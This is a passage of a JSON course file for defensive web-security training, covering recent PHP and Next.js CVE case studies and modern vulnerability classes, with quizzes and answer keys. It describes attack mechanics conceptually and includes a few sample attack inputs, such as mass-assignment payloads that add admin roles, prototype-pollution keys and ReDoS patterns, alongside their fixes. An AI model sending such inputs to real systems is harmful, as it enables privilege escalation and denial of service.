steps, negative qty | Flawed developer assumptions in state machine | Strict server-side state machine verification | Ch 11 |\n| **Insecure Deserialization** | Serialized object gadget chains | Unsafe native object unpacking | Avoid native deserialization; use plain JSON | Ch 19 |\n",
        "keyTakeaways": [
          "Keep this master reference handy as your quick cheat sheet during active web application audits.",
          "Notice that almost all vulnerabilities share the same root cause: failing to separate instructions from data."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-idx-1",
        "question": "Which defensive principle eliminates both SQL Injection and OS Command Injection across all modern web frameworks?",
        "options": [
          "Doubling the length of the server's TLS key.",
          "Strictly separating code/instructions from data using parameterized interfaces, ensuring user input can never alter execution logic.",
          "Installing client-side browser extensions.",
          "Using Base64 encoding on all database fields."
        ],
        "correctIndex": 1,
        "explanation": "Both SQLi and Command Injection occur when user data escapes its data container and is executed as code. Parameterized APIs pass data through dedicated channels where it can never be parsed as instructions.",
        "difficulty": "Easy"
      },
      {
        "id": "q-idx-2",
        "question": "Which combination of HTTP security headers provides defense-in-depth against XSS, Clickjacking, and credential transmission over insecure channels?",
        "options": [
          "`Server: Apache` and `Content-Type: text/html`",
          "`Content-Security-Policy`, `X-Frame-Options: DENY`, `Strict-Transport-Security (HSTS)`, and `Set-Cookie: ...; Secure; HttpOnly; SameSite=Strict`",
          "`Accept: */*` and `Connection: keep-alive`",
          "`X-Powered-By: PHP` and `Cache-Control: public`"
        ],
        "correctIndex": 1,
        "explanation": "This suite of modern security headers enforces TLS encryption (HSTS), blocks inline script execution (CSP), forbids clickjacking frames (X-Frame-Options), and safeguards cookies from XSS and CSRF.",
        "difficulty": "Medium"
      }
    ],
    "level": "Basic",
    "topics": [
      {
        "title": "Subject Index & Reference Guide",
        "subtopics": [
          "Alphabetical Index of Attack Primitives & Defensive Controls",
          "Cross-Reference of CVEs, Tools, Functions, and Vulnerability Classes"
        ]
      }
    ]
  },
  {
    "id": "cve-case-studies",
    "number": 23,
    "title": "Real-World CVE Case Studies (2024\u20132026)",
    "subtitle": "Root-Cause Breakdown of Recent Critical PHP & Web Vulnerabilities",
    "icon": "shield-alert",
    "category": "Methodology & Review",
    "level": "Advanced",
    "readingTime": "35 min",
    "overview": "Connect WAHH handbook theory to real, publicly disclosed critical CVEs from 2024\u20132026 (including PHP core releases from Oct\u2013Dec 2026, PHP-CGI CVE-2024-4577, and Next.js CVE-2025-29927). Focuses on root cause, conceptual attack flow, detection indicators, and official remediation \u2014 no weaponized exploit code included.",
    "topics": [
      {
        "title": "PHP Core & Runtime CVEs (2024\u20132026)",
        "subtopics": [
          "CVE-2026-151070 & CVE-2026-128988 (Multibyte Escaping Bypasses)",
          "CVE-2026-151113, CVE-2026-150630 & CVE-2026-150691 (mod_php & OPcache JIT)",
          "CVE-2026-129289 & CVE-2026-115560 (PHP-FPM Smuggling & Session UAF)",
          "CVE-2026-109618 & CVE-2026-109619 (PHP2Shell OOM Handling)",
          "CVE-2024-4577 (Windows PHP-CGI Best-Fit Mapping)"
        ]
      },
      {
        "title": "Modern Framework CVEs & OWASP Top 10:2025",
        "subtopics": [
          "CVE-2025-29927 (Next.js Middleware Header Trust Bypass)",
          "Mapping Real CVEs to WAHH Chapters & OWASP Top 10:2025"
        ]
      }
    ],
    "sections": [
      {
        "id": "cve-overview-table",
        "title": "Recent High-Severity CVE Summary (2024\u20132026)",
        "content": "\n### Public Advisory Snapshot\nThese real, patched vulnerabilities show the exact root-cause patterns taught in WAHH \u2014 canonicalization mismatches, escaping bypasses, trusted internal headers, and unsafe cleanup/error paths:\n\n| CVE ID | Component | Flaw Class | CVSS | Fixed Versions | WAHH Chapter |\n|:---|:---|:---|:---|:---|:---|\n| `CVE-2026-151070` | PHP `mysqlnd` (`gb18030`) | SQL escaping bypass (SQLi) | 9.3 | 8.6.1 / 8.5.14 / 8.4.29 / 8.3.38 / 8.2.37 | Ch 2, Ch 9 |\n| `CVE-2026-128988` | PHP `escapeshellcmd`/`arg` | Multibyte shell escaping bypass | 9.2 | 8.6.1 / 8.5.14 / 8.4.29 / 8.3.38 / 8.2.37 | Ch 2, Ch 10 |\n| `CVE-2026-151113` | Apache `mod_php` | Memory corruption (internal redirect) | 9.2 | 8.6.1 / 8.5.14 / 8.4.29 / 8.3.38 / 8.2.37 | Ch 16, Ch 18 |\n| `CVE-2026-150630` | Apache `mod_php` | Memory corruption (aborted SSI/`virtual()`) | 9.2 | 8.6.1 / 8.5.14 / 8.4.29 / 8.3.38 / 8.2.37 | Ch 16, Ch 18 |\n| `CVE-2026-150691` | PHP OPcache JIT | JIT engine memory corruption | High/Crit | 8.6.1 / 8.5.14 / 8.4.29 / 8.3.38 / 8.2.37 | Ch 16 |\n| `CVE-2026-129289` | PHP-FPM | FastCGI request smuggling (RCE) | 9.2 | 8.5.13 / 8.4.28 / 8.3.37 / 8.2.36 | Ch 17, Ch 18 |\n| `CVE-2026-115560` | PHP Session serializer | Use-after-free (mixed handlers) | High/Crit | 8.5.13 / 8.4.28 / 8.3.37 / 8.2.36 | Ch 7, Ch 19 |\n| `CVE-2026-109618` / `109619` | PHP Core (\"PHP2Shell\") | OOM `longjmp()` cleanup corruption | 9.2 | 8.5.12 / 8.4.27 / 8.3.36 / 8.2.35 | Ch 16, Ch 18 |\n| `CVE-2024-4577` | Windows PHP-CGI | Best-Fit encoding argument injection | 9.8 | 8.3.8 / 8.2.20 / 8.1.29 | Ch 2, Ch 3, Ch 10 |\n| `CVE-2025-29927` | Next.js (self-hosted) | Internal header auth bypass | 9.1 | 12.3.5 / 13.5.9 / 14.2.25 / 15.2.3 | Ch 5, Ch 8, Ch 17 |\n\n> **Defensive Focus**: All examples below explain conceptual mechanics and defense only (no weaponized exploit strings or attack scripts). PHP 8.2 also reached EOL at the end of December 2026 \u2014 migrate production apps to PHP 8.3+.\n",
        "keyTakeaways": [
          "Almost every modern critical CVE maps directly back to core WAHH principles: boundary trust, canonicalization, and code-vs-data separation.",
          "Tracking End-of-Life (EOL) dates is critical because unsupported branches stop receiving security fixes."
        ]
      },
      {
        "id": "cve-php-dec-2026",
        "title": "Case Study 1: PHP December 2026 Security Wave (15 Fixes)",
        "content": "\n### Background (Released December 17, 2026)\nThe PHP security team shipped **8.6.1, 8.5.14, 8.4.29, 8.3.38, and 8.2.37** fixing 15 vulnerabilities \u2014 five rated Critical, typically triggered by specific configurations or legacy character sets.\n\n### A. Multibyte Escaping Bypasses (`CVE-2026-151070` & `CVE-2026-128988`)\n* **Where it happens**: `mysqlnd` when using the `gb18030` charset (`CVE-2026-151070`, CVSS 9.3), and `escapeshellcmd()` / `escapeshellarg()` under legacy multibyte locales like GBK or GB18030 (`CVE-2026-128988`, CVSS 9.2).\n* **Conceptual Attack Flow**:\n```\n1. Application accepts user text and passes it to a legacy string-escaping helper.\n2. App/DB or OS locale uses a variable-width multibyte encoding (GBK / GB18030).\n3. Escape function and downstream parser disagree on where a multi-byte character ends.\n4. An escape delimiter (backslash/quote) gets swallowed into a preceding byte sequence,\n   allowing following bytes to break out of the data context into SQL or shell syntax.\n```\n* **Why This Matters (WAHH Ch 2 & Ch 9)**: String escaping is fragile across encoding boundaries. It is the exact reason parameterization beats escaping every time!\n* **Hardening & Remediation**:\n  - Upgrade to **PHP 8.6.1 / 8.5.14 / 8.4.29 / 8.3.38 / 8.2.37**+.\n  - Use **UTF-8 (`utf8mb4`)** end-to-end instead of legacy multibyte charsets.\n  - Replace manual escaping with **prepared statements (PDO/mysqli)** and avoid invoking shell commands with user input altogether.\n\n### B. `mod_php` & OPcache JIT Memory Corruption (`CVE-2026-151113`, `CVE-2026-150630`, `CVE-2026-150691`)\n* **Root Cause**: Unsafe internal state lifecycle during Apache `mod_php` internal redirects (`151113`), aborted `virtual()` / SSI includes (`150630`), and optimizations inside the OPcache JIT engine (`150691`).\n* **Hardening & Remediation**:\n  - Prefer **PHP-FPM** process isolation over legacy Apache `mod_php` where possible.\n  - Disable OPcache JIT (`opcache.jit=off`) if not strictly required for performance.\n  - Keep Apache and PHP binaries patched together.\n",
        "keyTakeaways": [
          "Never rely on escaping functions for SQL or shell safety when encodings can mismatch \u2014 use parameterized APIs and UTF-8.",
          "Disable optional runtime attack surfaces like OPcache JIT when unused."
        ]
      },
      {
        "id": "cve-php-oct-nov-2026",
        "title": "Case Study 2: PHP2Shell (Oct 2026) & PHP-FPM Smuggling (Nov 2026)",
        "content": "\n### A. \"PHP2Shell\" Emergency \u2014 `CVE-2026-109618` & `CVE-2026-109619` (Oct 2026)\n* **Severity**: CVSS 9.2 (Added to CISA KEV due to active exploitation).\n* **Fixed in**: **PHP 8.5.12, 8.4.27, 8.3.36, 8.2.35** (and later releases).\n* **Conceptual Attack Flow (OOM Cleanup Corruption)**:\n```\n1. A crafted multipart/form-upload request drives parsing memory past `memory_limit`.\n2. PHP aborts parsing immediately via `longjmp()` while internal structs are half-initialized.\n3. Request shutdown / cleanup routines execute assuming those structs hold valid pointers.\n4. Treating invalid/partially initialized memory as valid data corrupts runtime state\n   and opens a path toward unauthenticated RCE.\n```\n* **OWASP 2025 Link**: **A10:2025 \u2013 Mishandling of Exceptional Conditions** (new category!) \u2014 errors and out-of-memory aborts must leave memory and state completely consistent.\n* **Defense & Detection**:\n  - Upgrade immediately to patched PHP versions (never stop at checking only PHP code \u2014 patch the runtime!).\n  - Enforce strict upload size/part limits at the reverse proxy (`client_max_body_size` in Nginx) before requests reach PHP.\n  - Alert on repeated abnormal `Allowed memory size exhausted` spikes during POST/multipart uploads.\n\n### B. PHP-FPM Request Smuggling & Session UAF (Nov 2026)\n* **`CVE-2026-129289` (CVSS 9.2)**: FastCGI connection-reuse desync when front-end proxies reuse persistent FastCGI connections alongside certain file-input handling, letting one crafted request confuse request boundaries.\n* **`CVE-2026-115560`**: Session serializer bug / use-after-free when shared session stores mix incompatible serialization handlers.\n* **Fixed in**: **PHP 8.5.13, 8.4.28, 8.3.37, 8.2.36**.\n* **Defense**:\n  - Patch PHP-FPM and review `fastcgi_keep_conn` settings between proxy and FPM.\n  - Standardize a single safe session serializer (`php_serialize`) across all apps sharing a session store.\n",
        "keyTakeaways": [
          "Exceptional paths (Out-of-Memory aborts, aborted requests) are prime hunting grounds for runtime vulnerabilities.",
          "Proxy-to-backend connection reuse (FastCGI/HTTP keep-alive) requires strict framing agreement."
        ]
      },
      {
        "id": "cve-2024-4577",
        "title": "Case Study 3: PHP-CGI Windows Argument Injection (CVE-2024-4577)",
        "content": "\n### Overview\n* **CVE**: `CVE-2024-4577` (`GHSA-3qgc-jrrr-25jv`) | **CVSS**: 9.8 (Critical)\n* **Affected**: Windows servers running PHP in CGI mode (`< 8.3.8`, `< 8.2.20`, `< 8.1.29`, and EOL PHP 7/5).\n* **Historical Context**: A **patch bypass** of the 12-year-old `CVE-2012-1823` fix!\n\n### Step-by-Step Conceptual Mechanism (Canonicalization Mismatch)\n```\n1. Old 2012 fix blocks query strings starting with literal ASCII hyphen '-' (0x2D)\n   so attackers cannot pass PHP CLI options like config overrides.\n2. Windows runs with certain multibyte code pages (e.g., CP932 Japanese, CP936/CP950 Chinese).\n3. Request supplies a visually similar Unicode character (Soft Hyphen, U+00AD) in place of '-'.\n4. PHP's check runs BEFORE Windows conversion -> sees U+00AD != '-' -> ALLOWS IT!\n5. Win32 API applies \"Best-Fit\" character mapping when converting to the ANSI code page ->\n   silently turns U+00AD into standard ASCII hyphen '-' (0x2D).\n6. php-cgi.exe parses the resulting token as a real command-line flag, overriding runtime config.\n```\n> **Connect to WAHH Chapter 2**: This is the textbook example of why **security validation must never happen before final canonicalization/normalization**!\n\n### Defensive Verification & Remediation\n* **Primary Fix**: Upgrade to **PHP 8.3.8+**, **8.2.20+**, or **8.1.29+** (EOL PHP 8.0/7/5 must migrate).\n* **Architecture Fix**: Stop exposing `php-cgi.exe` on Windows; use **FastCGI/IIS**, **PHP-FPM** (Linux/container), or **mod_fcgid** safely configured.\n* **Version Check (safe, local)**:\n```bash\nphp -v\n```\n* **WAF / Proxy Indicator**: Alert on unexpected non-ASCII encodings (e.g. `%AD`) in query strings targeting `.php` endpoints.\n",
        "keyTakeaways": [
          "Always check how downstream OS APIs normalize or 'best-fit map' Unicode characters after your filter runs.",
          "Patch bypasses happen frequently when fixes rely on blacklisting a single literal character like '-'."
        ]
      },
      {
        "id": "cve-2025-29927",
        "title": "Case Study 4: Next.js Middleware Auth Bypass (CVE-2025-29927)",
        "content": "\n### Overview\n* **CVE**: `CVE-2025-29927` | **CVSS**: 9.1 (Critical)\n* **Affected**: Self-hosted Next.js applications relying on Middleware for auth (`12.x < 12.3.5`, `13.x < 13.5.9`, `14.x < 14.2.25`, `15.x < 15.2.3`).\n* **OWASP 2025 Mapping**: **A01:2025 \u2013 Broken Access Control** & **A02:2025 \u2013 Security Misconfiguration**.\n\n### Step-by-Step Conceptual Mechanism (Trusted Internal Header)\n```\n1. Next.js uses an internal HTTP header (`x-middleware-subrequest`) to track sub-requests\n   and prevent middleware from calling itself in an infinite loop.\n2. Self-hosted servers in vulnerable versions accepted this header straight from external traffic\n   without verifying it originated internally inside the server runtime.\n3. A client adds that internal header to a request targeting a protected route.\n4. Framework mistakes the external request for an already-processed internal sub-request\n   and skips middleware execution completely (skipping auth/redirect checks).\n5. If backend API/page handlers do not re-verify the session (no defense-in-depth),\n   unauthorized access succeeds.\n```\n\n### Patch & Defense-in-Depth\n* **Upgrade**: `next@12.3.5`, `13.5.9`, `14.2.25`, or `15.2.3`+.\n* **Edge/Proxy Workaround** (Nginx example \u2014 strip untrusted internal header at perimeter):\n```nginx\nproxy_set_header x-middleware-subrequest \"\";\n```\n* **Architectural Lesson (WAHH Ch 8 & Ch 17)**: **Never put authorization in only one outer middleware layer.** Always verify user session and object permissions inside each data/API handler (Data Access Layer).\n",
        "keyTakeaways": [
          "Never trust internal control headers arriving across an untrusted network boundary.",
          "Enforce defense-in-depth authorization inside your API/data layer \u2014 not solely in edge middleware."
        ]
      },
      {
        "id": "cve-owasp-2025-map",
        "title": "OWASP Top 10:2025 & Audit Checklist",
        "content": "\n### How Modern Web Risks Align (OWASP Top 10:2025)\n| Rank | Category | Key Shift / Real-World Example |\n|:---|:---|:---|\n| **A01** | Broken Access Control *(incl. SSRF)* | SSRF merged into A01; IDOR & `CVE-2025-29927` |\n| **A02** | Security Misconfiguration | Exposed CGI modes, default headers, permissive CORS |\n| **A03** | Software Supply Chain Failures *(New)* | Compromised npm/composer packages, CI pipelines, SBOM gaps |\n| **A04** | Cryptographic Failures | Unsigned JWTs (`alg: none`), weak secrets, plaintext tokens |\n| **A05** | Injection | SQLi (`CVE-2026-151070`), CMDi (`CVE-2026-128988`), XSS |\n| **A06** | Insecure Design | Race conditions, missing state machines, checkout logic flaws |\n| **A07** | Authentication Failures | Timing enumeration, missing MFA/rate limits |\n| **A08** | Software or Data Integrity Failures | Unsafe deserialization, mixed session serializers (`CVE-2026-115560`) |\n| **A09** | Security Logging & Alerting Failures | Missing alerts for auth/OOM/403 spikes |\n| **A10** | Mishandling of Exceptional Conditions *(New)* | OOM `longjmp()` state corruption (`CVE-2026-109618`), leaked stack traces |\n\n### Safe Real-World Learning Path (100% Legal Practice)\n1. **Local Vulnerable Labs**: Practice inside this academy's `server.py` labs + OWASP Juice Shop / DVWA.\n2. **Official Guided Labs**: PortSwigger Web Security Academy (built by the WAHH authors).\n3. **Version & Advisory Reading**: Practice reading NVD / GitHub Security Advisories (`GHSA`) and identifying *root cause \u2192 affected versions \u2192 patch diff* for every major CVE.\n",
        "keyTakeaways": [
          "Great AppSec engineers read CVE advisories to spot the root-cause pattern, then check their own stack for the same flaw class.",
          "Always practice exploitation skills only on systems you own or have explicit written authorization to test."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-cve-1",
        "question": "What was the fundamental root cause of PHP-CGI `CVE-2024-4577` (CVSS 9.8) on Windows?",
        "options": [
          "Weak TLS cipher suites in Apache",
          "Windows 'Best-Fit' character-encoding conversion mapped a Unicode character (like Soft Hyphen U+00AD) into ASCII '-' AFTER PHP's filter ran, bypassing the CVE-2012-1823 fix",
          "A hardcoded admin password in php.ini",
          "Missing CSRF tokens on login forms"
        ],
        "correctIndex": 1,
        "explanation": "Validating input before OS-level character conversion allowed non-ASCII characters to turn into CLI option hyphens inside the Windows API, injecting arguments into php-cgi.exe.",
        "difficulty": "Medium"
      },
      {
        "id": "q-cve-2",
        "question": "Which vulnerability class caused `CVE-2025-29927` in self-hosted Next.js applications?",
        "options": [
          "Buffer overflow in V8",
          "SQL injection in Prisma ORM",
          "Improper trust of a client-supplied internal header (`x-middleware-subrequest`), causing middleware authorization checks to be skipped",
          "Insecure file upload extension check"
        ],
        "correctIndex": 2,
        "explanation": "External clients could supply an internal loop-prevention header that self-hosted Next.js blindly trusted, skipping middleware auth. Fix by upgrading and enforcing auth inside API/data handlers.",
        "difficulty": "Easy"
      },
      {
        "id": "q-cve-3",
        "question": "Why are `CVE-2026-151070` (mysqlnd `gb18030` SQLi) and `CVE-2026-128988` (multibyte shell escaping bypass) strong arguments against string escaping?",
        "options": [
          "Escaping makes pages load slower in browsers",
          "When the escaper and downstream parser disagree on multibyte character boundaries, escape delimiters can be swallowed; parameterization avoids mixing code and data",
          "Prepared statements automatically encrypt network traffic",
          "UTF-8 does not support special characters"
        ],
        "correctIndex": 1,
        "explanation": "Legacy variable-width encodings cause parsing mismatches across boundaries. Parameterized queries (SQL) and argv arrays without shell invocation (OS commands) structurally prevent injection.",
        "difficulty": "Hard"
      },
      {
        "id": "q-cve-4",
        "question": "Which new OWASP Top 10:2025 category directly highlights flaws like PHP's `CVE-2026-109618` (OOM `longjmp()` leaving partially initialized state during cleanup)?",
        "options": [
          "A03:2025 \u2013 Software Supply Chain Failures",
          "A04:2025 \u2013 Cryptographic Failures",
          "A10:2025 \u2013 Mishandling of Exceptional Conditions",
          "A07:2025 \u2013 Authentication Failures"
        ],
        "correctIndex": 2,
        "explanation": "A10:2025 covers improper handling of errors, aborts, and out-of-memory conditions that leave applications in inconsistent, exploitable states.",
        "difficulty": "Medium"
      },
      {
        "id": "q-cve-5",
        "question": "If you cannot immediately upgrade a self-hosted Next.js app vulnerable to `CVE-2025-29927`, what is the recommended reverse-proxy mitigation?",
        "options": [
          "Enable directory listing in Nginx",
          "Strip/clear the incoming external `x-middleware-subrequest` header at the reverse proxy before forwarding to Next.js",
          "Change the HTTP port from 443 to 8443",
          "Base64-encode all cookies"
        ],
        "correctIndex": 1,
        "explanation": "Removing the untrusted external `x-middleware-subrequest` header at Nginx/Traefik/Cloudflare blocks spoofed sub-request bypass attempts while you schedule the upgrade.",
        "difficulty": "Easy"
      },
      {
        "id": "q-cve-6",
        "question": "What defensive lesson applies to PHP-FPM request smuggling (`CVE-2026-129289`) and reverse-proxy architectures in general?",
        "options": [
          "Front-end proxies and backend runtimes must strictly agree on message/connection framing, and runtime binaries must be patched promptly",
          "HTTP/1.1 automatically prevents FastCGI desync",
          "Only frontend JavaScript frameworks can suffer from smuggling",
          "Disabling logging fixes smuggling"
        ],
        "correctIndex": 0,
        "explanation": "Smuggling flaws happen whenever a proxy and backend parse request boundaries differently across reused connections. Keep both patched and verify connection-reuse configs.",
        "difficulty": "Medium"
      }
    ]
  },
  {
    "id": "extended-vulns",
    "number": 24,
    "title": "Extended & Modern Web Vulnerabilities (Low \u2192 Critical)",
    "subtitle": "24 Additional Vulnerability Classes: SSO, Cloud, Client-Side, API & AI Security",
    "icon": "layers",
    "category": "Methodology & Review",
    "level": "Advanced",
    "readingTime": "45 min",
    "overview": "Closes the remaining modern and classic web security gaps from Low/Minor bugs up to Critical RCE & SSO compromises: OAuth 2.0 / OIDC / SAML, Prototype Pollution, Web Cache Poisoning & Deception, Mass Assignment, Zip Slip, EL/JNDI/Log4j & SSI Injection, Dependency Confusion, Prompt/LLM Injection, Subdomain Takeover, DOM Clobbering, Blind & Mutation XSS, ReDoS, XS-Leaks, CSV Injection, Email Header Injection, and Reverse Tabnabbing.",
    "topics": [
      {
        "title": "Low & Minor Vulnerabilities",
        "subtopics": [
          "CSV / Formula Injection",
          "Email Header Injection",
          "Reverse Tabnabbing"
        ]
      },
      {
        "title": "Medium Client-Side & Infrastructure Bugs",
        "subtopics": [
          "Subdomain Takeover",
          "DOM Clobbering",
          "Blind XSS & Mutation XSS (mXSS)",
          "ReDoS (Regular Expression DoS)",
          "XS-Leaks (Cross-Site Leaks)"
        ]
      },
      {
        "title": "High & Critical API, Cache, Runtime & AI Risks",
        "subtopics": [
          "Mass Assignment (API Auto-Binding)",
          "Zip Slip (Archive Extraction Traversal)",
          "Web Cache Poisoning & Web Cache Deception",
          "Prototype Pollution (JavaScript / Node.js)",
          "OAuth 2.0, OIDC & SAML Flaws",
          "EL, JNDI / Log4j & SSI Injection",
          "Dependency Confusion & Prompt / LLM Injection"
        ]
      }
    ],
    "cheatSheet": [
      {
        "title": "CSV Injection",
        "probe": "Cells starting with = + - @",
        "payload": "Prefix with single quote (') on export",
        "defense": "Neutralize leading formula chars in CSV/XLSX exports."
      },
      {
        "title": "Email Header Inj.",
        "probe": "CR/LF (\\r\\n) in Name/Subject",
        "payload": "Reject \\r and \\n characters",
        "defense": "Use structured mail libraries; strip CR/LF from headers."
      },
      {
        "title": "Reverse Tabnabbing",
        "probe": "<a target=\"_blank\">",
        "payload": "rel=\"noopener noreferrer\"",
        "defense": "Always add rel=noopener noreferrer (modern browsers default)."
      },
      {
        "title": "Mass Assignment",
        "probe": "Extra JSON fields (role, is_admin)",
        "payload": "POST /api/profile {\"name\":\"Alice\",\"role\":\"admin\",\"balance\":9999}",
        "defense": "Explicit DTO allowlist (e.g., display_name, bio only)."
      },
      {
        "title": "Nested Mass Assign",
        "probe": "Top-level role/is_admin blocked",
        "payload": "{\"display_name\":\"Alice\",\"meta\":{\"is_admin\":true}}",
        "defense": "Validate strict flat schema/DTOs; disallow recursive object merging."
      },
      {
        "title": "Zip Slip",
        "probe": "Archive entries containing ../",
        "payload": "Verify resolved path starts with target_dir + sep",
        "defense": "Reject absolute paths & '..' during archive extraction."
      },
      {
        "title": "Prototype Pollution",
        "probe": "__proto__, constructor.prototype",
        "payload": "Filter forbidden keys in recursive merge",
        "defense": "Use Object.create(null), Map, or schema validation."
      },
      {
        "title": "OAuth / OIDC",
        "probe": "Missing state, loose redirect_uri",
        "payload": "Enforce PKCE + exact redirect_uri match",
        "defense": "Validate state, nonce, PKCE, and iss/aud claims."
      },
      {
        "title": "ReDoS",
        "probe": "Nested quantifiers (a+)+",
        "payload": "Use linear-time regex engines (RE2)",
        "defense": "Avoid catastrophic backtracking; limit input length."
      }
    ],
    "sections": [
      {
        "id": "ext-low-tier",
        "title": "Tier 1 \u2014 Low & Minor Vulnerabilities",
        "content": "\n### 1. CSV / Formula Injection *(Low \u2192 Medium)*\n* **Root Cause**: Exporting untrusted user strings directly into CSV/Excel files without neutralizing leading formula trigger characters (`=`, `+`, `-`, `@`, tab, CR). When opened in Excel or LibreOffice Calc, spreadsheet software may interpret the cell as a formula.\n* **Fix**: Prefix dangerous cells with a single quote (`'`) or export as strict JSON/safe XLSX text cells. Never evaluate untrusted user strings as formulas.\n\n### 2. Email Header Injection *(Low \u2192 Medium)*\n* **Root Cause**: Passing raw user input (e.g., contact form Name, Subject, Reply-To) containing carriage-return/line-feed (`\\r\\n`) bytes into raw SMTP headers. This lets attackers append unintended headers such as `Bcc:` or alter email bodies.\n* **Fix**: Reject any `\\r` or `\\n` characters in single-line header fields and use modern mail APIs/SDKs that separate header parameters safely.\n\n### 3. Reverse Tabnabbing *(Low / Best Practice)*\n* **Root Cause**: Opening external links with `target=\"_blank\"` without `rel=\"noopener noreferrer\"` historically let the opened tab redirect the original tab via `window.opener.location` to a phishing page.\n* **Fix**: Always include `rel=\"noopener noreferrer\"` on external `_blank` links (modern browsers also imply `noopener` by default, but explicit attributes protect older clients and silence linter findings).\n",
        "keyTakeaways": [
          "Even Low-severity findings (CSV Injection, CRLF in email headers, Tabnabbing) indicate missing output/boundary hygiene.",
          "Export format context matters: CSV requires formula neutralization just like HTML requires entity encoding."
        ]
      },
      {
        "id": "ext-medium-client-infra",
        "title": "Tier 2 \u2014 Medium Client-Side & Infrastructure Bugs",
        "content": "\n### 4. Subdomain Takeover *(Medium \u2192 High)*\n* **Root Cause**: A DNS record (`CNAME`, `A`, or `NS`) points to a third-party cloud service (GitHub Pages, S3, Azure, Netlify, Heroku) whose target resource was deleted, leaving the DNS entry dangling. An attacker claims the unused resource name on that provider and serves content under your trusted domain (enabling phishing, cookie theft, or CSP bypass).\n* **Fix**: Delete DNS records immediately when decommissioning cloud resources; maintain automated DNS inventory checks.\n\n### 5. DOM Clobbering *(Medium)*\n* **Root Cause**: User-supplied HTML elements with `id` or `name` attributes overwrite global JavaScript properties on `window` or `document` (e.g., `<img name=\"config\">`). If scripts rely on fallback globals like `window.config || defaultConfig`, attackers can hijack client-side control flow or script URLs.\n* **Fix**: Use strict Content Security Policy (CSP), sanitize HTML with DOMPurify (`SANITIZE_DOM`), and never trust bare global variables for security-critical settings (`let cfg = ...` instead of `window.cfg`).\n\n### 6. Blind XSS & Mutation XSS (mXSS) *(Medium \u2192 High)*\n* **Blind XSS**: Stored payload fires inside an internal, out-of-band surface the attacker cannot directly see (e.g., admin support dashboard, log viewer, moderation queue). *Defense*: Apply the exact same contextual output encoding & CSP inside internal admin panels as on public pages!\n* **Mutation XSS (mXSS)**: Occurs when an HTML sanitizer parses markup as safe, then the browser's DOM parser mutates/re-parses it (especially across HTML, SVG, and MathML namespaces) into executable script markup. *Defense*: Keep sanitizers (e.g., DOMPurify) up to date, avoid custom regex sanitizers, and enforce strict CSP.\n\n### 7. ReDoS \u2014 Regular Expression Denial of Service *(Medium)*\n* **Root Cause**: Backtracking regex engines take exponential time on inputs designed to exploit nested quantifiers such as `(a+)+$` or `([a-zA-Z]+)*$`, hanging the event loop/worker thread and causing DoS (especially severe in single-threaded Node.js!).\n* **Fix**: Avoid nested/overlapping quantifiers, cap input lengths before regex matching, lint regexes in CI, or use linear-time engines (e.g., Google `RE2`).\n\n### 8. XS-Leaks (Cross-Site Leaks) *(Medium)*\n* **Root Cause**: Side-channel techniques that infer small bits of cross-origin state (e.g., whether a user is logged in, or whether a private search matched) via browser observable signals like response timing, error vs. load events, frame counts, or redirect behavior \u2014 even without directly reading cross-origin responses!\n* **Fix**: Deploy modern cross-origin isolation headers: `Cross-Origin-Opener-Policy: same-origin` (COOP), `Cross-Origin-Resource-Policy: same-origin` (CORP), `Fetch Metadata` (`Sec-Fetch-Site`) checks, and consistent status codes.\n",
        "keyTakeaways": [
          "Internal admin panels need the same XSS encoding and CSP as public-facing apps to stop Blind XSS.",
          "COOP/CORP/Fetch Metadata headers significantly shrink XS-Leaks side channels."
        ]
      },
      {
        "id": "ext-high-api-cache-file",
        "title": "Tier 3 \u2014 High API, Archive & Web Cache Flaws",
        "content": "\n### 9. Mass Assignment (API Auto-Binding) *(High \u2014 OWASP API3 / A08)*\n* **Root Cause**: Frameworks bind incoming JSON/form keys directly onto database models (`User.update(req.body)`). An attacker appends privileged fields such as `role`, `is_admin`, `verified`, or `balance` to elevate privileges or alter state.\n* **Fix**: Explicitly allowlist writable fields via typed DTOs / schemas (e.g., Zod, Pydantic, Rails strong parameters):\n```python\n# VULNERABLE\nuser.update(**request.json)\n\n# SECURE (explicit allowlist)\nallowed = {k: request.json[k] for k in (\"display_name\", \"bio\") if k in request.json}\nuser.update(**allowed)\n```\n\n### 10. Zip Slip (Archive Extraction Traversal) *(High \u2192 Critical)*\n* **Root Cause**: Extracting uploaded `.zip`/`.tar` archives without verifying that each member's resolved destination stays inside the extraction folder. Entries containing `../../` overwrite arbitrary server files (configs, SSH keys, or executable templates).\n* **Fix**: Canonicalize every entry destination path and enforce the strict trailing-slash boundary check before writing:\n```python\nimport os\ndest = os.path.realpath(os.path.join(base_dir, member_name))\nif os.path.commonpath([os.path.realpath(base_dir), dest]) != os.path.realpath(base_dir):\n    raise ValueError(\"Unsafe archive path detected!\")\n```\n\n### 11. Web Cache Poisoning & Web Cache Deception *(High)*\n* **Web Cache Poisoning**: An attacker discovers an *unkeyed input* (e.g., a header not included in the CDN/cache key) that gets reflected or alters the cached response. The poisoned response is then cached and served to every subsequent victim visiting that URL.\n  * *Defense*: Include security-relevant inputs in cache keys or stop reflecting unkeyed headers (`X-Forwarded-Host`, `X-Original-URL`).\n* **Web Cache Deception**: Tricks a CDN/proxy into caching a **private authenticated response** (like `/account/profile` accessed via a cache-rule-matching static suffix such as `.css`) so the attacker can fetch the cached sensitive page unauthenticated.\n  * *Defense*: Configure cache rules strictly by explicit content-type / `Cache-Control: private, no-store` on authenticated responses rather than URL file extension alone; normalize paths consistently between CDN and origin.\n",
        "keyTakeaways": [
          "Always use explicit field allowlists (DTOs) instead of blind JSON-to-model binding.",
          "Never cache authenticated dynamic pages based solely on URL file extensions."
        ]
      },
      {
        "id": "ext-massassign-playbook",
        "title": "Step-by-Step Mass Assignment Playbook: Easy → Nested Object Bypass → DTO Allowlist",
